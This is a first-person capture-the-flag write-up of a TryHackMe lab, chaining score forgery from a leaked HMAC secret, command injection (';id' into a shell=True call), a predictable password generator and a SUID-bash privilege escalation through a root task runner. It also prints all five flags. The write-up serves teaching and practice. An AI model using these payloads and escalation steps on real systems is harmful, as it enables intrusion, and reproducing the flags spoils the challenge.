# TryHackMe Advent of Cyber 2026 — Day 1
# Cyber Creek Side Quest | Boot 2 Root

<p align="center">
  <img src="https://img.shields.io/badge/TryHackMe-Advent%20of%20Cyber-red?style=for-the-badge&logo=tryhackme" />
  <img src="https://img.shields.io/badge/Side%20Quest-Cyber%20Creek-purple?style=for-the-badge" />
  <img src="https://img.shields.io/badge/Difficulty-Easy-brightgreen?style=for-the-badge" />
  <img src="https://img.shields.io/badge/Platform-Linux-black?style=for-the-badge&logo=linux" />
</p>

> **Day 1 of my Advent of Cyber Side Quest journey.**
>
> In this challenge, I investigated a vulnerable web application, forged a game score using an exposed HMAC secret, exploited a command injection vulnerability, recovered an operator password, and eventually escalated privileges to root.

---

## Table of Contents

- [Challenge Overview](#-challenge-overview)
- [Attack Chain](#-attack-chain)
- [1. Reconnaissance](#1--reconnaissance)
- [2. Web Application Analysis](#2--web-application-analysis)
- [3. Score Forgery](#3--score-forgery)
- [4. Initial Access -- Command Injection](#4--initial-access----command-injection)
- [5. Enumeration as Relay](#5--enumeration-as-relay)
- [6. Credential Discovery -- Operator](#6--credential-discovery----operator)
- [7. Privilege Escalation -- Root](#7--privilege-escalation----root)
- [8. Flag Collection](#8--flag-collection)
- [9. Vulnerability Summary](#9--vulnerability-summary)
- [10. What I Learned](#10--what-i-learned)

---

## 🎯 Challenge Overview

| Category | Details |
|---|---|
| Platform | TryHackMe |
| Event | Advent of Cyber 2026 |
| Side Quest | Cyber Creek |
| Day | Day 1 |
| Challenge | Boot 2 Root |
| Difficulty | Easy |
| Target OS | Linux |
| Open Ports | 22, 31337 |
| Initial Access | Web application command injection |
| Privilege Escalation | Insecure root maintenance runner |
| Flags | 5 |

### Objective

The objective was to investigate the target machine, exploit its weaknesses, gain access to the underlying Linux system, and retrieve all five flags.

---

## 🗺️ Attack Chain

The following diagram summarizes the exploitation path I followed throughout the challenge.

```text
                   TARGET MACHINE
                         |
                         v
                 NMAP RECONNAISSANCE
                         |
                         v
                WEB APPLICATION ANALYSIS
                         |
                         v
                 EXPOSED HMAC SECRET
                         |
                         v
                    SCORE FORGERY
                         |
                         v
                    /vault ACCESS
                         |
                         v
                  COMMAND INJECTION
                         |
                         v
                   USER: relay
                         |
                         v
                  FILE ENUMERATION
                         |
                         v
                  PASSWORD RECOVERY
                         |
                         v
                  USER: operator
                         |
                         v
                ROOT MAINTENANCE RUNNER
                         |
                         v
                 PRIVILEGE ESCALATION
                         |
                         v
                       ROOT
```

---

# 1. Reconnaissance

I started by scanning the target machine to identify open ports, running services, and their versions.

### Nmap Scan

```bash
nmap -sC -sV -p- <MACHINE_IP>
```

### Results

The scan revealed two open ports:

| Port | Service | Version |
|---|---|---|
| 22/tcp | SSH | OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 |
| 31337/tcp | HTTP | Werkzeug 3.1.9 / Python 3.12.3 |

The most interesting discovery was the HTTP service running on port `31337`.

I opened the web application in my browser:

```text
http://<MACHINE_IP>:31337/
```

The page displayed a portal titled:

**Cypher Creek Ransom Portal**

The application contained a game-like scoreboard and a vault section.

Instead of immediately trying random inputs, I decided to inspect the application's source files and understand how the scoreboard worked.

---

# 2. Web Application Analysis

While inspecting the application, I discovered two interesting JavaScript files:

```text
/static/sha256.js
/static/game.js
```

I opened `game.js` and started reviewing its contents.

### Discovering the Secret

During the source-code analysis, I found the following variable:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";
```

This immediately caught my attention.

The application was using an HMAC-based mechanism to validate submitted scores, but the secret required to generate valid signatures was exposed directly inside client-side JavaScript.

This meant that anyone who could access the website could also retrieve the secret.

### Why This Was Vulnerable

Client-side JavaScript is delivered to the browser and can be inspected by users.

Therefore, storing sensitive cryptographic secrets in frontend code defeats the purpose of keeping those secrets confidential.

Since I had discovered the secret, I moved on to testing whether I could generate a valid score signature myself.

---

# 3. Score Forgery

The application used an HMAC function to sign the submitted score.

Because the secret was exposed, I could reproduce the signature-generation process.

I opened the browser developer console and executed the following JavaScript:

### Forging the Score

```javascript
let sig = hmacSha256Hex(
    "yeti-loves-round-numbers",
    "999999"
);

fetch('/api/score', {
    method: 'POST',
    headers: {
        'Content-Type': 'application/json'
    },
    body: JSON.stringify({
        score: 999999,
        sig: sig
    })
})
.then(r => r.json())
.then(console.log);
```

### Server Response

```json
{
    "message": "That's... not supposed to happen.",
    "ok": true,
    "won": true
}
```

The server accepted the forged score and returned:

```json
"won": true
```

This confirmed that the score validation could be bypassed by generating a valid HMAC signature using the exposed secret.

With the winning session established, I navigated to:

```text
/vault
```

This unlocked the next stage of the challenge.

### 🚩 Flag 1

```text
THM{never_trust_a_client_side_scoreboard}
```

---

# 4. Initial Access -- Command Injection

After accessing the vault, I found a recovery form that requested a household name.

The form appeared to interact with the backend to recover files from the Cypher Stream.

I investigated how the application handled the submitted input.

### Analyzing the Backend

The vulnerable Python logic was:

```python
household = request.form.get("household", "")

cmd = "/opt/cypher-stream/recover.sh " + household

out = subprocess.check_output(
    cmd,
    shell=True,
    stderr=subprocess.STDOUT,
    timeout=10
)
```

### Understanding the Vulnerability

The application directly concatenated user-controlled input into a shell command.

The most important part was:

```python
shell=True
```

Because the application passed the constructed command to a shell, special shell characters could alter the command being executed.

This introduced an **OS command injection vulnerability**.

### Testing Command Injection

I tested the recovery form by submitting:

```bash
;id
```

The application returned information about the user executing the command.

### Command Output

```text
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

This confirmed that arbitrary commands were being executed under the `relay` account.

I had successfully obtained command execution on the target system.

### Initial Access Achieved

```text
User: relay
UID: 1001
```

At this stage, I continued enumerating the machine to identify sensitive files and possible paths to higher privileges.

### 🚩 Flag 2

I located the first user flag at:

```text
/home/relay/user.txt
```

Flag:

```text
THM{the_stream_gives_up_its_files}
```

---

# 5. Enumeration as Relay

After gaining access as `relay`, I started looking for useful files, command history, credentials, and application-related directories.

One of the first things I checked was the shell history.

### Reviewing Bash History

```bash
cat ~/.bash_history
```

The history revealed several interesting references:

```text
/opt/cypher-stream
keygen.py
flag_enum.txt
su operator
```

These entries suggested that the `/opt/cypher-stream` directory contained important information.

I decided to investigate it further.

### Discovering the Third Flag

I inspected the flag file:

```bash
cat /opt/cypher-stream/flag_enum.txt
```

The file contained the third flag.

### 🚩 Flag 3

```text
THM{the_key_was_hiding_in_the_comments}
```

The filename and the command history also gave me another lead: `keygen.py`.

I suspected that this script might contain information related to the operator account.

---

# 6. Credential Discovery -- Operator

Next, I examined the password-generation script.

### Inspecting keygen.py

```bash
cat /opt/cypher-stream/keygen.py
```

The script contained the following logic:

```python
#!/usr/bin/env python3

import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()

    digest = hashlib.sha256(
        (hostname + ROTATION_SALT).encode()
    ).hexdigest()

    return digest[:16]

if __name__ == "__main__":
    print(operator_password())
```

### Understanding the Password Generation

After examining the code, I understood how the operator password was generated.

The script:

1. Retrieved the machine's hostname.
2. Combined it with a hardcoded salt.
3. Generated a SHA-256 hash of the combined string.
4. Returned the first 16 hexadecimal characters.

The important part was that both the salt and the generation algorithm were available to me.

I only needed the hostname to reproduce the password.

### Finding the Hostname

```bash
hostname
```

Output:

```text
tryhackme-2404
```

### Generating the Operator Password

Since the script already contained the password-generation logic, I executed it:

```bash
python3 /opt/cypher-stream/keygen.py
```

Generated password:

```text
88986b5ea2e6d9c5
```

This gave me the credentials needed to switch to the operator account.

### Switching Users

```bash
su operator
```

After entering the generated password, I successfully switched from `relay` to `operator`.

I now had access to a more privileged account.

### 🚩 Flag 4

I checked the operator's home directory:

```bash
cat /home/operator/operator.txt
```

Flag:

```text
THM{same_recipe_every_time}
```

---

# 7. Privilege Escalation -- Root

With access to the `operator` account, my next objective was to investigate how the machine handled privileged operations.

During process enumeration, I discovered a root-owned Python maintenance script:

```text
/opt/cypher-stream/relay-maintenance-runner.py
```

The process was running as root:

```text
root ... /usr/bin/python3 /opt/cypher-stream/relay-maintenance-runner.py
```

This was worth investigating because privileged background processes can sometimes introduce privilege escalation opportunities.

## Analyzing the Maintenance Runner

I inspected the script and found that it monitored the following directory:

```text
/home/operator/maintenance
```

The relevant logic was:

```python
TASKS_DIR = "/home/operator/maintenance"

OPERATOR_UID = pwd.getpwnam("operator").pw_uid

def process_once():

    if not os.path.isdir(TASKS_DIR):
        return

    for name in os.listdir(TASKS_DIR):

        path = os.path.join(TASKS_DIR, name)

        try:
            st = os.lstat(path)
        except FileNotFoundError:
            continue

        if not stat.S_ISREG(st.st_mode):
            continue

        if st.st_uid != OPERATOR_UID:
            continue

        time.sleep(2)

        try:
            subprocess.run(
                ["/bin/bash", path],
                timeout=10
            )
        except Exception:
            pass

        try:
            os.remove(path)
        except FileNotFoundError:
            pass
```

### Identifying the Weakness

After reviewing the code, I identified the problem.

The maintenance runner:

- Monitored a directory writable by the operator account.
- Accepted regular files owned by the operator.
- Executed those files using `/bin/bash`.
- Ran as root.

The critical issue was that the root process trusted and executed scripts controlled by an unprivileged user.

This created an opportunity to execute commands with root privileges.

## Exploiting the Maintenance Runner

Since I had access to the operator account, I created a script inside the maintenance directory.

The objective was to copy Bash into `/tmp` and give the copied binary the SUID permission bit.

### Creating the Maintenance Task

```bash
cat > /home/operator/maintenance/pwn.sh << 'EOF'
#!/bin/bash

cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash

EOF
```

The script was owned by the operator account, satisfying the maintenance runner's ownership check.

The root process eventually detected the file and executed it.

### Understanding the Payload

The script performed two operations:

**1. Copy Bash**

```bash
cp /bin/bash /tmp/rootbash
```

This created a copy of Bash in `/tmp`.

**2. Set the SUID bit**

```bash
chmod +s /tmp/rootbash
```

This enabled the SUID permission bit on the copied binary.

Because the script was executed by the root maintenance process, the resulting binary had root ownership and SUID permissions.

### Verifying the Binary

I checked whether the file had been created:

```bash
ls -la /tmp/rootbash
```

After confirming its permissions, I executed:

```bash
/tmp/rootbash -p
```

The `-p` option allowed Bash to preserve its effective privileges.

### Confirming Root Access

```bash
whoami
```

Output:

```text
root
```

I had successfully escalated from `operator` to root.

### 🚩 Flag 5 — Root Flag

Finally, I retrieved the root flag:

```bash
cat /root/root.txt
```

Flag:

```text
THM{the_yeti_trusted_too_soon}
```

**Root access achieved. Challenge completed.**

---

# 8. Flag Collection

All five flags recovered during the challenge:

| # | Flag | Stage |
|---|---|---|
| 1 | `THM{never_trust_a_client_side_scoreboard}` | Score forgery |
| 2 | `THM{the_stream_gives_up_its_files}` | Initial access |
| 3 | `THM{the_key_was_hiding_in_the_comments}` | File enumeration |
| 4 | `THM{same_recipe_every_time}` | Operator access |
| 5 | `THM{the_yeti_trusted_too_soon}` | Root access |

<details>
<summary><b>Click to reveal all five flags</b></summary>

```text
THM{never_trust_a_client_side_scoreboard}
THM{the_stream_gives_up_its_files}
THM{the_key_was_hiding_in_the_comments}
THM{same_recipe_every_time}
THM{the_yeti_trusted_too_soon}
```

</details>

---

# 9. Vulnerability Summary

| Vulnerability | Component | Impact |
|---|---|---|
| Exposed HMAC secret | `game.js` | Allowed score forgery |
| OS command injection | Vault recovery form | Command execution as `relay` |
| Predictable password generation | `keygen.py` | Operator account compromise |
| Insecure privileged task execution | Maintenance runner | Root privilege escalation |

### Attack Path Summary

```text
Exposed HMAC Secret
        |
        v
Score Forgery
        |
        v
Vault Access
        |
        v
Command Injection
        |
        v
relay
        |
        v
Password Generation Analysis
        |
        v
operator
        |
        v
Insecure Maintenance Runner
        |
        v
ROOT
```

---

# 10. What I Learned

This challenge covered several important concepts that I encountered during the exploitation process.

### Web Application Security

- Inspecting frontend JavaScript files for exposed secrets.
- Understanding HMAC-based validation.
- Identifying weaknesses in client-side trust.
- Forging application requests.

### Linux Enumeration

- Reviewing shell history.
- Investigating application directories.
- Inspecting Python scripts.
- Understanding Linux users and permissions.
- Identifying interesting running processes.

### Exploitation

- Testing OS command injection.
- Obtaining command execution through a vulnerable web application.
- Analyzing predictable credential-generation mechanisms.
- Understanding insecure privileged automation.
- Exploiting SUID binaries for privilege escalation.

### Main Security Takeaways

**1. Never trust the client with secrets.**

Anything delivered to the browser can be inspected. Cryptographic secrets must remain on the server.

**2. Never execute unsanitized user input through a shell.**

Applications should avoid unsafe command construction and use safer APIs with proper input validation.

**3. Passwords must not be predictable.**

Combining a hostname with a hardcoded salt does not provide secure credential generation.

**4. Privileged automation needs strict security controls.**

A root process should never blindly execute scripts that an unprivileged user can create or modify.

---

# 🏁 Conclusion

Cyber Creek was a practical demonstration of how multiple security weaknesses can be chained together to compromise an entire Linux system.

The challenge started with a simple inspection of frontend JavaScript, which revealed an exposed HMAC secret. That discovery allowed me to forge the scoreboard and access the vault.

From there, a command injection vulnerability provided initial access as `relay`. Further enumeration exposed a predictable password-generation mechanism, allowing me to become `operator`.

Finally, I identified an insecure root maintenance runner that executed operator-controlled scripts with root privileges. By abusing this behavior, I obtained a SUID Bash binary and successfully escalated to root.

The biggest takeaway from this challenge:

> **A system does not need one critical vulnerability to be compromised. Several smaller weaknesses, when chained together, can result in complete system compromise.**

---

<p align="center">
  <b>TryHackMe Advent of Cyber 2026 — Day 1</b><br>
  <b>Cyber Creek Side Quest</b><br><br>
  <i>Five flags. Multiple vulnerabilities. One complete path to root.</i>
</p>

---

**Disclaimer:** This write-up documents activity performed in an authorized TryHackMe lab environment for educational purposes.